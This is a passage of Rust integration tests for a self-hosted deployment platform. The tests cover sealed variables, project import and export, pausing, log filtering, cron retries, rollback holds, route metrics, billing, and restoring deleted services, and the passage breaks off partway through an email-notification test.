    let (st, v) = call(&w.api, "PATCH", &db_vars, Some(json!({"seal": ["PASS"]}))).await;
    assert_eq!(st, StatusCode::OK, "{v}");
    let (_, v) = call(&w.api, "PATCH", &db_vars, Some(json!({"set": {"PASS": "s3cret"}}))).await;
    let pass = v["vars"].as_array().unwrap().iter().find(|x| x["name"] == "PASS").unwrap().clone();
    assert_eq!((pass["sealed"].as_bool(), pass["masked"].as_str()), (Some(true), Some("••••••••")), "{v}");
    assert!(call(&w.api, "GET", &format!("{db_vars}/values"), None).await.1.get("PASS").is_none());
    let api_vars = format!("/v1/apps/services/{id}/environments/production/variables");
    let (_, vals) = call(&w.api, "GET", &format!("{api_vars}/values"), None).await;
    assert!(vals.get("DB_URL").is_none() && vals["SELF"] == "api-", "a reference that reads it is sealed too: {vals}");
    let (_, d) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/deploys"), Some(json!({}))).await;
    let d = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    let (_, body) = visit_deployment(&w, &host(&api["environments"][0]["url"]), d["id"].as_str().unwrap()).await;
    assert_eq!(body["vars"]["DB_URL"], "postgres://app:s3cret@db.production.internal:5432/x", "the app still gets it");
    let staging = db_vars.replace("production", "staging");
    let (st, _) = call(&w.api, "PUT", staging.trim_end_matches("/variables"), Some(json!({"variables_from": "production"}))).await;
    assert_eq!(st, StatusCode::OK);
    let (_, listed) = call(&w.api, "GET", &staging, None).await;
    assert!(!listed["vars"].as_array().unwrap().iter().any(|v| v["name"] == "PASS"), "a copy leaves sealed ones behind: {listed}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_compose_file_is_read_as_a_project_without_making_anything() {
    let w = world().await;
    let compose = "services:\n  web:\n    image: ghcr.io/acme/web:1\n    ports: [\"8080:3000\"]\n    environment: [\"MODE=prod\", \"DATABASE_URL=postgres://u:p@db:5432/x\"]\n    depends_on: [db]\n  db:\n    image: postgres:17\n";
    let (st, v) = call(&w.api, "POST", "/v1/apps/import", Some(json!({ "compose": compose }))).await;
    assert_eq!(st, StatusCode::OK, "{v}");
    let web = &v["apps"]["web"];
    assert_eq!(web["source"], json!({ "kind": "image", "image": "ghcr.io/acme/web:1" }), "{v}");
    assert_eq!((web["run"]["port"].as_u64(), &web["links"], &web["variables"]), (Some(3000), &json!([{ "kind": "postgres", "name": "db" }]), &json!({ "MODE": "prod" })), "{v}");
    assert_eq!(v["databases"]["db"]["kind"], "postgres", "{v}");
    assert!(v["roll_toml"].as_str().unwrap().contains("[apps.web]") && v["notes"].as_array().is_some_and(|n| !n.is_empty()), "{v}");
    // Read, not made; and a file that isn't a project says why.
    let (_, all) = call(&w.api, "GET", "/v1/apps/services", None).await;
    assert_eq!(all, json!([]));
    let (st, v) = call(&w.api, "POST", "/v1/apps/import", Some(json!({ "roll_toml": "[apps.web]\nimage = \"a\"\nrepo = \"b/c\"\n" }))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{v}");
    assert!(v["error"].as_str().unwrap().contains("app web"), "{v}");
    // Another platform's file (Render's Blueprint): its services and database, as a project.
    let render = "services:\n  - type: web\n    name: api\n    rootDir: server\n    startCommand: node index.js\n    envVars:\n      - key: DATABASE_URL\n        fromDatabase: { name: main, property: connectionString }\n      - key: SECRET\n        generateValue: true\ndatabases:\n  - name: main\n";
    let (st, v) = call(&w.api, "POST", "/v1/apps/import", Some(json!({ "render": render }))).await;
    assert_eq!(st, StatusCode::OK, "{v}");
    assert_eq!((&v["apps"]["api"]["links"], &v["databases"]["main"]["kind"], &v["apps"]["api"]["generate"]), (&json!([{ "kind": "postgres", "name": "main" }]), &json!("postgres"), &json!(["SECRET"])), "{v}");
    assert_eq!(call(&w.api, "POST", "/v1/apps/import", Some(json!({ "render": render, "compose": "x" }))).await.0, StatusCode::BAD_REQUEST, "one file at a time");
    // A repo's own roll.toml (a "deploy to roll" link): what to set, what to make (a secret only),
    // what to ask whoever deploys it.
    w.code.files.lock().insert("roll.toml".into(), "[apps.web]\nrepo = \"acme/site\"\n[apps.web.variables]\nNODE_ENV = \"production\"\nSESSION_SECRET = { generate = \"secret\" }\nSTRIPE_KEY = { ask = \"Your Stripe secret key\" }\n".into());
    let (st, imp) = call(&w.api, "POST", "/v1/apps/import", Some(json!({"repo": "acme/site"}))).await;
    assert_eq!(st, StatusCode::OK, "{imp}");
    let web = &imp["apps"]["web"];
    assert_eq!((&web["variables"], &web["generate"], &web["ask"][0]["name"]), (&json!({"NODE_ENV": "production"}), &json!(["SESSION_SECRET"]), &json!("STRIPE_KEY")), "{imp}");
    w.code.files.lock().insert("roll.toml".into(), "[apps.web]\nrepo = \"acme/site\"\n[apps.web.variables]\nX = { generate = \"uuid\" }\n".into());
    assert_eq!(call(&w.api, "POST", "/v1/apps/import", Some(json!({"repo": "acme/site"}))).await.0, StatusCode::BAD_REQUEST, "only secrets are made");
    // A public Git repository's root roll.toml, read by URL: its folders are Git URL services at
    // that folder on the branch it was read from.
    let git = Arc::new(GitHost::default());
    git.commit(&[("roll.toml", "[apps.web]\nroot = \"web\"\nlinks = [\"db\"]\n[databases.db]\nkind = \"postgres\"\n"), ("README.md", "a site")]);
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}/git/acme/site", listener.local_addr().unwrap());
    let app = code_git::router(git.clone(), code_git::ServerConfig::default());
    tokio::spawn(async move { axum::serve(listener, app).await.unwrap() });
    let (st, imp) = call(&w.api, "POST", "/v1/apps/import", Some(json!({ "git": url }))).await;
    assert_eq!(st, StatusCode::OK, "{imp}");
    assert_eq!((&imp["apps"]["web"]["source"], &imp["apps"]["web"]["branch"], &imp["databases"]["db"]["kind"]), (&json!({ "kind": "git", "url": url, "root": "web" }), &json!("main"), &json!("postgres")), "{imp}");
    git.commit(&[("README.md", "no file")]);
    let (st, e) = call(&w.api, "POST", "/v1/apps/import", Some(json!({ "git": url }))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{e}");
    assert!(e["error"].as_str().unwrap().contains("has no roll.toml"), "{e}");
    // The dashboard's starter templates (apps/dashboard/src/lib/templates): each imports, on a
    // public image, with run settings a service takes (merged as creation merges them).
    let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../apps/dashboard/src/lib/templates");
    let mut n = 0;
    for f in std::fs::read_dir(&dir).unwrap() {
        let path = f.unwrap().path();
        let text = std::fs::read_to_string(&path).unwrap();
        let (st, imp) = call(&w.api, "POST", "/v1/apps/import", Some(json!({ "roll_toml": text }))).await;
        assert_eq!(st, StatusCode::OK, "{}: {imp}", path.display());
        for (name, app) in imp["apps"].as_object().unwrap() {
            assert_eq!(app["source"]["kind"], "image", "{name}: a template runs a public image");
            apps_control::model::Run::default().merged(Some(&app["run"])).unwrap_or_else(|e| panic!("{name}: {e}"));
        }
        n += 1;
    }
    assert!(n >= 5, "{n} templates in {}", dir.display());
}

/// A paused environment (Render's Suspend): a worker's instances stop and stay stopped through
/// the reaper's passes, nothing deploys, runs or wakes, and resuming brings it back.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_paused_worker_stays_stopped_until_its_resumed() {
    let w = world().await;
    let (svc, _) = image_service(&w, "billing", json!({"type": "worker", "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let env = format!("/v1/apps/services/{id}/environments/production");
    get_until(&w.api, &env, |e| e["state"] == "running").await;
    let (st, e) = call(&w.api, "PUT", &env, Some(json!({ "paused": true }))).await;
    assert_eq!((st, &e["paused"]), (StatusCode::OK, &json!(true)), "{e}");
    get_until(&w.api, &env, |e| e["state"] == "stopped").await;
    // The reaper passes and keeps no floor.
    for _ in 0..5 {
        w.apps.live(&id, "production").tick().await;
    }
    let (_, e) = call(&w.api, "GET", &env, None).await;
    assert_eq!(e["state"], "stopped", "{e}");
    let (_, list) = call(&w.api, "GET", "/v1/apps/services", None).await;
    assert!(list[0]["environments"][0]["attention"].as_array().unwrap().contains(&json!("paused")), "{list}");
    let (st, v) = call(&w.api, "POST", &format!("{env}/deploys"), Some(json!({}))).await;
    assert_eq!(st, StatusCode::CONFLICT, "nothing deploys: {v}");
    let (st, v) = call(&w.api, "POST", &format!("{env}/jobs"), Some(json!({ "command": "true" }))).await;
    assert_eq!(st, StatusCode::CONFLICT, "nothing runs: {v}");
    // Resumed: back at its floor.
    let (st, e) = call(&w.api, "PUT", &env, Some(json!({ "paused": false }))).await;
    assert_eq!(st, StatusCode::OK, "{e}");
    assert!(e.get("paused").is_none(), "{e}");
    get_until(&w.api, &env, |e| e["state"] == "running").await;
}

/// What an app's line says its level is (JSON, logfmt, a leading `ERROR`) filters its log:
/// `level=warn` is warnings and worse, and a line that says none isn't one.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_apps_log_filters_by_the_level_its_lines_say() {
    let w = world().await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let out = w.apps.logs.sink(format!("env:{id}/production"), apps_control::logs::Stream::Stdout);
    for line in [r#"{"level":"info","msg":"ready"}"#, r#"{"level":"error","msg":"db down"}"#, "level=warn msg=slow", "an error in prose", "FATAL out of memory"] {
        out.line(line);
    }
    let path = format!("/v1/apps/services/{id}/environments/production/logs?level=warn&tail=100");
    let (st, lines) = call(&w.api, "GET", &path, None).await;
    assert_eq!(st, StatusCode::OK, "{lines}");
    let got: Vec<(&str, &str)> = lines.as_array().unwrap().iter().map(|l| (l["level"].as_str().unwrap_or(""), l["text"].as_str().unwrap())).collect();
    assert_eq!(got, [("error", r#"{"level":"error","msg":"db down"}"#), ("warn", "level=warn msg=slow"), ("fatal", "FATAL out of memory")]);
    let (st, v) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/logs?level=loud"), None).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{v}");
    // And by a line's fields, JSON's or logfmt's (Railway's @attr:value).
    let (_, lines) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/logs?where=msg:slow&tail=100"), None).await;
    assert_eq!(lines.as_array().unwrap().iter().map(|l| l["text"].as_str().unwrap()).collect::<Vec<_>>(), ["level=warn msg=slow"]);
    let (_, lines) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/logs?where=level:*%20-level:info&tail=100"), None).await;
    assert_eq!(lines.as_array().unwrap().len(), 2, "{lines}");
}

/// A failed cron run is tried again as `run.retries` allows (Cloud Run Jobs' retries), each try
/// its own run; only the last failure is a `cron.failed`.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_failed_cron_run_is_retried_and_only_the_last_failure_is_an_incident() {
    let w = world_with(|c| c.cron_retry_after = Duration::from_millis(20)).await;
    let (_, cron) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "nightly", "source": {"kind": "image", "image": "busybox"}, "run": {"type": "cron", "schedule": "0 3 * * *", "retries": 2}, "variables": {"FAKE_EXIT": "1"} }))).await;
    let cid = cron["id"].as_str().unwrap().to_string();
    assert_eq!(settled(&w, &cid, "production", cron["environments"][0]["latest"]["id"].as_str().unwrap()).await["status"], "active");
    let runs = format!("/v1/apps/services/{cid}/environments/production/runs");
    let (st, r) = call(&w.api, "POST", &runs, Some(json!({}))).await;
    assert!(st.is_success(), "{r}");
    // The last try's failure is the incident, written with it: once it's there, no try follows.
    let events = get_until(&w.api, "/v1/apps/events?after=0", |e| e["events"].as_array().is_some_and(|a| a.iter().any(|e| e["kind"] == "cron.failed"))).await;
    assert_eq!(events["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "cron.failed").count(), 1, "{events}");
    let all = call(&w.api, "GET", &runs, None).await.1;
    let tries: Vec<(u64, &str)> = all.as_array().unwrap().iter().map(|x| (x["attempt"].as_u64().unwrap(), x["status"].as_str().unwrap())).collect();
    assert_eq!(tries, [(3, "failed"), (2, "failed"), (1, "failed")], "newest first, no fourth try: {all}");
    let (st, v) = call(&w.api, "PATCH", &format!("/v1/apps/services/{cid}"), Some(json!({ "run": {"retries": 9} }))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{v}");
}

/// A project written as roll.toml reads back as the project: its services, their sources and the
/// settings that differ from a new one's, a variable by name and never its value.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_project_is_written_as_roll_toml_that_reads_back() {
    let w = world().await;
    let (web, _) = image_service(&w, "web", json!({"port": 80, "min_instances": 1, "health_path": "/healthz"})).await;
    let (_, cron) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "nightly", "source": {"kind": "image", "image": "busybox"}, "run": {"type": "cron", "schedule": "0 3 * * *"} }))).await;
    assert!(cron["id"].is_string(), "{cron}");
    call(&w.api, "PATCH", &format!("/v1/apps/services/{}/environments/production/variables", web["id"].as_str().unwrap()), Some(json!({"set": {"API_KEY": "sk-live-123"}}))).await;
    // Another lasting environment, with its own size: written, and read back.
    call(&w.api, "PUT", &format!("/v1/apps/services/{}/environments/staging", web["id"].as_str().unwrap()), Some(json!({"run": {"max_instances": 1}}))).await;
    let (st, out) = call(&w.api, "POST", &format!("/v1/apps/projects/{}/export", w.project), Some(json!({}))).await;
    assert_eq!(st, StatusCode::OK, "{out}");
    let text = out["roll_toml"].as_str().unwrap();
    assert!(text.contains("API_KEY") && !text.contains("sk-live-123"), "a variable by name, never its value:\n{text}");
    // Read back by the parser roll up --all and the import use.
    let (st, back) = call(&w.api, "POST", "/v1/apps/import", Some(json!({ "roll_toml": text }))).await;
    assert_eq!(st, StatusCode::OK, "{back}\n{text}");
    assert_eq!(back["apps"]["web"]["source"], json!({"kind": "image", "image": "nginx:1.27"}), "{back}");
    assert_eq!((back["apps"]["web"]["run"]["port"].as_u64(), back["apps"]["web"]["run"]["min_instances"].as_u64(), back["apps"]["web"]["run"]["health_path"].as_str()), (Some(80), Some(1), Some("/healthz")), "{back}");
    assert_eq!((back["apps"]["nightly"]["run"]["type"].as_str(), back["apps"]["nightly"]["run"]["schedule"].as_str()), (Some("cron"), Some("0 3 * * *")), "{back}");
    assert_eq!(back["apps"]["web"]["environments"]["staging"]["run"]["max_instances"], 1, "{back}\n{text}");
}

/// After a rollback (Vercel's Instant Rollback) a push isn't put live: deploys are held until a
/// person deploys or resumes them. A person's own hold builds pushes to ready instead.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_rollback_holds_the_next_push_until_deploys_resume() {
    let w = world().await;
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    let first = svc["environments"][0]["latest"]["id"].as_str().unwrap().to_string();
    assert_eq!(settled(&w, &id, "production", &first).await["status"], "active");
    w.code.push("b2b2b2b2b2b2", "second", &[("server.js", "// v2")]);
    let second = get_until(&w.api, &format!("{base}/deploys"), |d| d.as_array().is_some_and(|a| a.len() == 2)).await[0]["id"].as_str().unwrap().to_string();
    assert_eq!(settled(&w, &id, "production", &second).await["status"], "active");
    let (_, back) = call(&w.api, "POST", &format!("{base}/deploys/{first}/rollback"), Some(json!({}))).await;
    assert_eq!(settled(&w, &id, "production", back["id"].as_str().unwrap()).await["status"], "active");
    let (_, env) = call(&w.api, "GET", &base, None).await;
    assert_eq!(env["held_after"], back["id"], "{env}");
    // A push while held: logged, not deployed.
    w.code.push("c3c3c3c3c3c3", "third", &[("server.js", "// v3")]);
    get_until(&w.api, &format!("{base}/logs?q=c3c3c3c3c3c3%20not%20deployed"), |l| l.as_array().is_some_and(|a| !a.is_empty())).await;
    let (_, all) = call(&w.api, "GET", &format!("{base}/deploys"), None).await;
    assert!(!all.as_array().unwrap().iter().any(|d| d["revision"] == "c3c3c3c3c3c3"), "held: {all}");
    // Resumed: the hold is gone (the next push deploys).
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({ "held": false }))).await;
    assert_eq!(st, StatusCode::OK, "{env}");
    assert!(env.get("held_after").is_none(), "{env}");
    w.code.push("d4d4d4d4d4d4", "fourth", &[("server.js", "// v4")]);
    let fourth = get_until(&w.api, &format!("{base}/deploys"), |d| d.as_array().is_some_and(|a| a.iter().any(|x| x["revision"] == "d4d4d4d4d4d4"))).await;
    let fourth = fourth.as_array().unwrap().iter().find(|x| x["revision"] == "d4d4d4d4d4d4").unwrap()["id"].as_str().unwrap().to_string();
    assert_eq!(settled(&w, &id, "production", &fourth).await["status"], "active");
    // A person's own hold (Netlify's locked deploys): a push builds to ready beside what's live,
    // putting it live keeps the hold, and only `held: false` ends it.
    let (_, env) = call(&w.api, "PUT", &base, Some(json!({ "held": true }))).await;
    assert_eq!((env["held"].as_bool(), env.get("held_after")), (Some(true), None), "{env}");
    w.code.push("e5e5e5e5e5e5", "fifth", &[("server.js", "// v5")]);
    let fifth = get_until(&w.api, &format!("{base}/deploys"), |d| d.as_array().is_some_and(|a| a.iter().any(|x| x["revision"] == "e5e5e5e5e5e5"))).await;
    let fifth = fifth.as_array().unwrap().iter().find(|x| x["revision"] == "e5e5e5e5e5e5").unwrap()["id"].as_str().unwrap().to_string();
    assert_eq!(settled(&w, &id, "production", &fifth).await["status"], "ready", "built, not live");
    assert_eq!(call(&w.api, "GET", &base, None).await.1["active"]["id"], fourth.as_str());
    let (_, live) = call(&w.api, "POST", &format!("{base}/deploys/{fifth}/rollback"), Some(json!({"keep_variables": true}))).await;
    assert_eq!(settled(&w, &id, "production", live["id"].as_str().unwrap()).await["status"], "active");
    let (_, env) = call(&w.api, "GET", &base, None).await;
    assert_eq!((env["held"].as_bool(), env.get("held_after")), (Some(true), None), "still the person's hold: {env}");
    let (_, env) = call(&w.api, "PUT", &base, Some(json!({ "held": false }))).await;
    assert!(env.get("held").is_none(), "{env}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn errors_and_latency_read_by_route() {
    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80, "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let h = host(&svc["environments"][0]["url"]);
    for p in ["/users/1", "/users/2?tab=a", "/users/3"] {
        assert_eq!(visit(&w, &h, p).await.0, StatusCode::OK);
    }
    // Every instance it has (a loaded host can have started another by now) answers 500s.
    let all = w.fake.instances(&id);
    let inst = all[0].0.clone();
    for (i, ..) in &all {
        w.fake.sicken(i);
    }
    assert_eq!(visit(&w, &h, "/checkout").await.0, StatusCode::INTERNAL_SERVER_ERROR);
    // Ids folded, the query dropped, the failing route counted as one.
    let mut v = Value::Null;
    for _ in 0..100 {
        v = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/routes?minutes=15"), None).await.1;
        if v["requests"].as_u64() >= Some(4) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let route = |r: &str| v["routes"].as_array().unwrap().iter().find(|x| x["route"] == r).cloned().unwrap_or_else(|| panic!("{v}"));
    assert_eq!((route("/users/:id")["requests"].as_u64(), route("/users/:id")["errors"].as_u64()), (Some(3), Some(0)), "{v}");
    assert_eq!((route("/checkout")["requests"].as_u64(), route("/checkout")["errors"].as_u64(), route("/checkout")["method"].as_str()), (Some(1), Some(1), Some("GET")), "{v}");
    // The same requests by the deployment and the instance that answered.
    let live = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await.1["active"]["id"].clone();
    assert_eq!((&v["deployments"][0]["deployment"], v["deployments"][0]["requests"].as_u64(), v["deployments"][0]["errors"].as_u64()), (&live, Some(4), Some(1)), "{v}");
    // By instance: all four, the first instance's among them (a busy machine may wake a second).
    let insts = v["instances"].as_array().unwrap();
    assert_eq!(insts.iter().map(|i| i["requests"].as_u64().unwrap()).sum::<u64>(), 4, "{v}");
    assert!(insts.iter().any(|i| i["instance"] == inst.as_str()), "{v}");
}

/// What runs is billed: requests through the proxy and the instance's CPU and memory reach the
/// environment's usage at the configured prices (the spend limit's test reads that usage into
/// the month), and the project's month reads by service.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn requests_and_cpu_through_the_proxy_are_billed() {
    let w = world().await;
    let (svc, _) = image_service(&w, "shop", json!({"port": 80, "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let h = host(&svc["environments"][0]["url"]);
    for _ in 0..3 {
        assert_eq!(visit(&w, &h, "/").await.0, StatusCode::OK);
    }
    for (name, ..) in w.fake.instances(&id) {
        w.fake.set_busy(&name, 0.5);
    }
    let mut today = Value::Null;
    for _ in 0..300 {
        w.apps.flush_meters(true).await;
        today = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/usage?days=1"), None).await.1["days"][0].clone();
        if today["requests"].as_f64() >= Some(3.0) && today["cpu_seconds"].as_f64() > Some(0.0) && today["gb_seconds"].as_f64() > Some(0.0) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(today["requests"].as_f64() >= Some(3.0) && today["cpu_seconds"].as_f64() > Some(0.0) && today["gb_seconds"].as_f64() > Some(0.0), "{today}");
    assert!(today["egress_bytes"].as_f64() > Some(0.0), "{today}");
    let p = apps_control::metrics::Prices::default();
    let f = |k: &str| today[k].as_f64().unwrap();
    let usd = f("cpu_seconds") * p.cpu_second + f("gb_seconds") * p.gb_second + f("egress_bytes") / 1e9 * p.egress_gb;
    assert!((today["usd"].as_f64().unwrap() - usd).abs() < 1e-12, "priced as configured: {today}");
    // The project's month by service (Railway's usage by service): the most costly first, and
    // this month's projection; a month to come is a 400.
    let (web, _) = image_service(&w, "web", json!({"port": 80})).await;
    let hour = code_sql::now_ms() / 3_600_000;
    let use_of = |cpu: f64| apps_control::store::UsageAdd { cpu_seconds: cpu, ..Default::default() };
    let web = web["id"].as_str().unwrap().to_string();
    w.apps.db(move |s| {
        s.add_usage(&id, "production", hour, &use_of(36_000.0))?;
        s.add_usage(&web, "production", hour, &use_of(3_600.0))
    })
    .await
    .unwrap();
    let (st, u) = call(&w.api, "GET", &format!("/v1/apps/projects/{}/usage", w.project), None).await;
    assert_eq!(st, StatusCode::OK, "{u}");
    let rows = u["rows"].as_array().unwrap();
    assert_eq!((rows[0]["name"].as_str(), rows[1]["name"].as_str()), (Some("shop"), Some("web")), "the most costly first: {u}");
    assert!(rows[0]["usd"].as_f64().unwrap() > rows[1]["usd"].as_f64().unwrap() && u["projected_usd"].as_f64().unwrap() >= u["total_usd"].as_f64().unwrap(), "{u}");
    assert_eq!(call(&w.api, "GET", &format!("/v1/apps/projects/{}/usage?month=2099-01", w.project), None).await.0, StatusCode::BAD_REQUEST);
}

/// A deleted service stops and is hidden, kept 48 hours for a restore (Railway's): its name,
/// volume and hostname wait, and a restore brings it back as it was. Deleted again, or once the
/// prune sweep finds it past 48 hours, it goes for good and leaves nothing running or kept: its
/// volume goes (after a last backup), and the project's network once no other service uses it.
/// Its roll secrets folders stay through a restore's window and go with it for good: as whoever
/// deletes it for good, or, for the sweep, whoever deleted it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_deleted_service_is_restored_or_goes_for_good() {
    use apps_control::integrations::{Deleter, FolderGone, SecretVar};
    struct Folders;
    static ASKED: Mutex<Vec<String>> = Mutex::new(Vec::new());
    #[async_trait]
    impl apps_control::integrations::SecretSource for Folders {
        fn name(&self) -> &'static str {
            "fake"
        }
        async fn resolve(&self, _: &str, _: &str, _: &str) -> anyhow::Result<Vec<SecretVar>> {
            Ok(Vec::new())
        }
        async fn delete_folders(&self, who: Deleter<'_>, _: &str, service: &str) -> anyhow::Result<Vec<FolderGone>> {
            let who = match who {
                Deleter::Asking(_) => "asking".to_string(),
                Deleter::Maker(m) => m.to_string(),
                Deleter::Nobody => "nobody".to_string(),
            };
            ASKED.lock().push(format!("{service} {who}"));
            Ok(vec![FolderGone { environment: "production".into(), kept: None }])
        }
    }
    let w = world_full(|_| {}, true, |d| d.secrets = Arc::new(Folders)).await;
    let (db, _) = image_service(&w, "db", json!({"type": "worker", "volume": {"mount": "/data", "size_gb": 1}})).await;
    let (web, _) = image_service(&w, "web", json!({"port": 80, "min_instances": 1})).await;
    let url = host(&web["environments"][0]["url"]);
    let (db, web) = (db["id"].as_str().unwrap().to_string(), web["id"].as_str().unwrap().to_string());
    let volume = apps_control::volume_name(&db, "production");
    w.fake.put_volume(&volume, b"rows");
    let net = apps_control::network_name(&w.project, "production");
    assert!(w.fake.networks().contains(&net), "{:?}", w.fake.networks());
    assert_eq!(visit(&w, &url, "/").await.0, StatusCode::OK);
    // The list a page at a time: after a service come the ones made after it.
    let (_, first) = call(&w.api, "GET", "/v1/apps/services?limit=1", None).await;
    let (_, next) = call(&w.api, "GET", &format!("/v1/apps/services?limit=1&after={db}"), None).await;
    assert_eq!((first[0]["id"].as_str(), first.as_array().unwrap().len(), next[0]["id"].as_str()), (Some(db.as_str()), 1, Some(web.as_str())), "{first} {next}");
    // Deleted: stopped, answering nothing, listed only as deleted; its name is still its own.
    assert_eq!(call(&w.api, "DELETE", &format!("/v1/apps/services/{web}"), None).await.0, StatusCode::NO_CONTENT);
    assert!(w.fake.instances(&web).iter().all(|(_, _, st)| *st != FakeState::Running), "{:?}", w.fake.instances(&web));
    assert_eq!(visit(&w, &url, "/").await.0, StatusCode::NOT_FOUND);
    assert_eq!(call(&w.api, "GET", &format!("/v1/apps/services/{web}"), None).await.0, StatusCode::NOT_FOUND);
    assert_eq!(call(&w.api, "GET", &format!("/v1/apps/services/{web}/environments/production/deploys"), None).await.0, StatusCode::NOT_FOUND);
    let (_, list) = call(&w.api, "GET", &format!("/v1/apps/services?project={}", w.project), None).await;
    assert!(list.as_array().unwrap().iter().all(|s| s["id"] != web.as_str()), "{list}");
    let (_, gone) = call(&w.api, "GET", &format!("/v1/apps/services?project={}&deleted=true", w.project), None).await;
    assert_eq!((gone[0]["id"].as_str(), gone[0]["purge_at"].as_i64().unwrap() - gone[0]["deleted_at"].as_i64().unwrap()), (Some(web.as_str()), 48 * 3600 * 1000), "{gone}");
    let (st, e) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "web", "source": {"kind": "image", "image": "nginx:1.27"} }))).await;
    assert!(st == StatusCode::CONFLICT && e["error"].as_str().unwrap().contains("restore it"), "{st} {e}");
    // Restored: as it was, answering at the same name.
    let (st, back) = call(&w.api, "POST", &format!("/v1/apps/services/{web}/restore"), None).await;
    assert_eq!((st, back["name"].as_str()), (StatusCode::OK, Some("web")), "{back}");
    let mut answered = StatusCode::NOT_FOUND;
    for _ in 0..200 {
        answered = visit(&w, &url, "/").await.0;
        if answered == StatusCode::OK {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(answered, StatusCode::OK);
    let (_, trail) = call(&w.api, "GET", &format!("/v1/apps/services/{web}/activity"), None).await;
    let kinds: Vec<&str> = trail.as_array().unwrap().iter().filter_map(|e| e["kind"].as_str()).collect();
    assert_eq!(kinds[..2], ["audit.restored", "audit.deleted"], "{trail}");
    assert!(ASKED.lock().is_empty(), "a restore can follow a delete: its folders stay");
    // Deleted twice: gone for good, its volume (after a last backup) and instances with it, and
    // its folders as whoever asks.
    assert_eq!(call(&w.api, "DELETE", &format!("/v1/apps/services/{db}"), None).await.0, StatusCode::NO_CONTENT);
    let (st, gone) = call(&w.api, "DELETE", &format!("/v1/apps/services/{db}"), None).await;
    assert_eq!((st, &gone["secrets"]), (StatusCode::OK, &json!({ "deleted": ["production"], "kept": [] })), "{gone}");
    assert_eq!(*ASKED.lock(), [format!("{db} asking")]);
    assert_eq!((w.fake.volume(&volume), w.fake.instances(&db).len()), (None, 0), "its volume and instances");
    assert!(w.fake.networks().contains(&net), "web still uses the network");
    assert_eq!(call(&w.api, "POST", &format!("/v1/apps/services/{db}/restore"), None).await.0, StatusCode::NOT_FOUND);
    // Past 48 hours, the prune sweep deletes it for good.
    assert_eq!(call(&w.api, "DELETE", &format!("/v1/apps/services/{web}"), None).await.0, StatusCode::NO_CONTENT);
    w.apps.store.set_deleted(&web, None, None).unwrap();
    w.apps.store.set_deleted(&web, Some(code_sql::now_ms() - 49 * 3600 * 1000), Some("usr_deleter")).unwrap();
    w.apps.prune().await;
    assert_eq!(ASKED.lock()[1], format!("{web} usr_deleter"), "the sweep's purge acts as whoever deleted it");
    assert_eq!(call(&w.api, "GET", &format!("/v1/apps/services?project={}&deleted=true", w.project), None).await.1, json!([]));
    assert!(!w.fake.networks().contains(&net) && w.fake.instances(&web).is_empty(), "{:?}", w.fake.networks());
}

/// A mail a fake mailbox took: (user, subject, text, its one-click unsubscribe link).
type Sent = (String, String, String, Option<String>);

#[derive(Default)]
struct FakeMail(parking_lot::Mutex<Vec<Sent>>);

#[async_trait::async_trait]
impl apps_control::integrations::Mailbox for FakeMail {
    fn on(&self) -> bool {
        true
    }
    async fn send(&self, user: &str, subject: &str, text: &str, unsubscribe: Option<&str>) -> anyhow::Result<()> {
        self.0.lock().push((user.into(), subject.into(), text.into(), unsubscribe.map(str::to_string)));
        Ok(())
    }
}

/// A project's owner is emailed what needs them from its first service on (Render's and
/// Vercel's default), only ever at their account (never an address a caller names); a removed
/// email target stays removed.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_projects_owner_is_emailed_by_default() {
    let w = world().await;
    let mail = Arc::new(FakeMail::default());
    w.apps.set_mailbox(mail.clone());
    w.ws.set_people(Arc::new(Accounts));
    let project = w.apps.deps.workspace.as_ref().unwrap().create("usr_ada", "shop", "", None).unwrap().id;
